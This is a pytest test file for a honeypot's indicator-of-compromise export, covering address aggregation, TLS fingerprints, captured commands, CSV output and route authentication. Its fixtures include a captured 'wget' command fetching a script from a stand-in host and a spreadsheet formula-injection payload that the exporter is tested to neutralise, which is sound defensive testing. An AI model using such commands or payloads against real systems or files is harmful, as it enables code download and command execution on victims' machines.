"""IOC export: addresses, TLS fingerprints and captured commands from the honeypot, public data only."""
import csv
import io

import pytest
from fastapi.testclient import TestClient

import ioc

ROWS = [
    {"ts": "2026-12-10T10:00:00", "src_ip": "203.0.113.5", "dst_port": 2222, "protocol": "ssh",
     "payload": "[ssh=SSH-2.0-libssh | login=root | cmd=wget http://198.51.100.9/x.sh | cmd=uname -a] ", "country": "XX"},
    {"ts": "2026-12-11T10:00:00", "src_ip": "203.0.113.5", "dst_port": 8080, "protocol": "http",
     "payload": "[ua=curl/8 | ja3=" + "a" * 32 + "] GET /", "country": "XX"},
    {"ts": "2026-12-11T11:00:00", "src_ip": "192.168.1.10", "dst_port": 8080, "protocol": "http", "payload": "x", "country": ""},
    {"ts": "2026-12-12T11:00:00", "src_ip": "203.0.113.77", "dst_port": 23, "protocol": "telnet", "payload": "", "country": "YY"},
]


def test_build_aggregates_per_address():
    d = ioc.build(ROWS, is_public=lambda ip: not ip.startswith("192.168."), ignored=lambda ip: ip == "203.0.113.77")
    ips = {i["ip"]: i for i in d["ips"]}
    assert set(ips) == {"203.0.113.5"}                   # private and whitelisted addresses are never exported
    a = ips["203.0.113.5"]
    assert a["hits"] == 2 and a["protocols"] == ["http", "ssh"]
    assert a["first_seen"] == "2026-12-10T10:00:00" and a["last_seen"] == "2026-12-11T10:00:00"


def test_fingerprints_and_commands():
    d = ioc.build(ROWS, is_public=lambda ip: True, ignored=lambda ip: False)
    assert d["ja3"] == [{"hash": "a" * 32, "hits": 1}]
    cmds = {c["command"] for c in d["commands"]}
    assert cmds == {"wget http://198.51.100.9/x.sh", "uname -a"}
    assert all(len(c["sha256"]) == 64 for c in d["commands"])
    assert d["urls"] == ["http://198.51.100.9/x.sh"]


def test_csv_has_one_row_per_indicator():
    d = ioc.build(ROWS, is_public=lambda ip: True, ignored=lambda ip: False)
    rows = list(csv.reader(io.StringIO(ioc.to_csv(d))))
    assert rows[0] == ["type", "value", "hits", "first_seen", "last_seen", "detail"]
    assert {r[0] for r in rows[1:]} == {"ip", "ja3", "command", "url"}


def test_csv_neutralises_formulas():
    d = {"ips": [], "ja3": [], "urls": [], "commands": [{"command": "=cmd|' /C calc'!A0", "sha256": "0" * 64, "hits": 1}]}
    out = ioc.to_csv(d)
    assert "\n=cmd" not in out and "'=cmd" in out


@pytest.fixture
def client():
    import app as _app
    return TestClient(_app.app)


def test_route_requires_login(client):
    assert client.get("/api/ioc").status_code == 401


def test_route_json_and_csv(client, monkeypatch):
    from routes import attacks
    monkeypatch.setattr(attacks, "_is_authed", lambda r: True)
    monkeypatch.setattr(attacks, "_query", lambda sql, params=(): ROWS)
    monkeypatch.setattr(attacks, "_is_public_ip", lambda ip: not ip.startswith("192.168."))
    monkeypatch.setattr(attacks, "_auto_block_ignored", lambda ip: False)
    j = client.get("/api/ioc").json()
    assert {i["ip"] for i in j["ips"]} == {"203.0.113.5", "203.0.113.77"}
    r = client.get("/api/ioc?format=csv&days=7")
    assert r.status_code == 200 and r.headers["content-type"].startswith("text/csv")
    assert "attachment" in r.headers["content-disposition"]
    assert client.get("/api/ioc?format=xml").status_code == 400
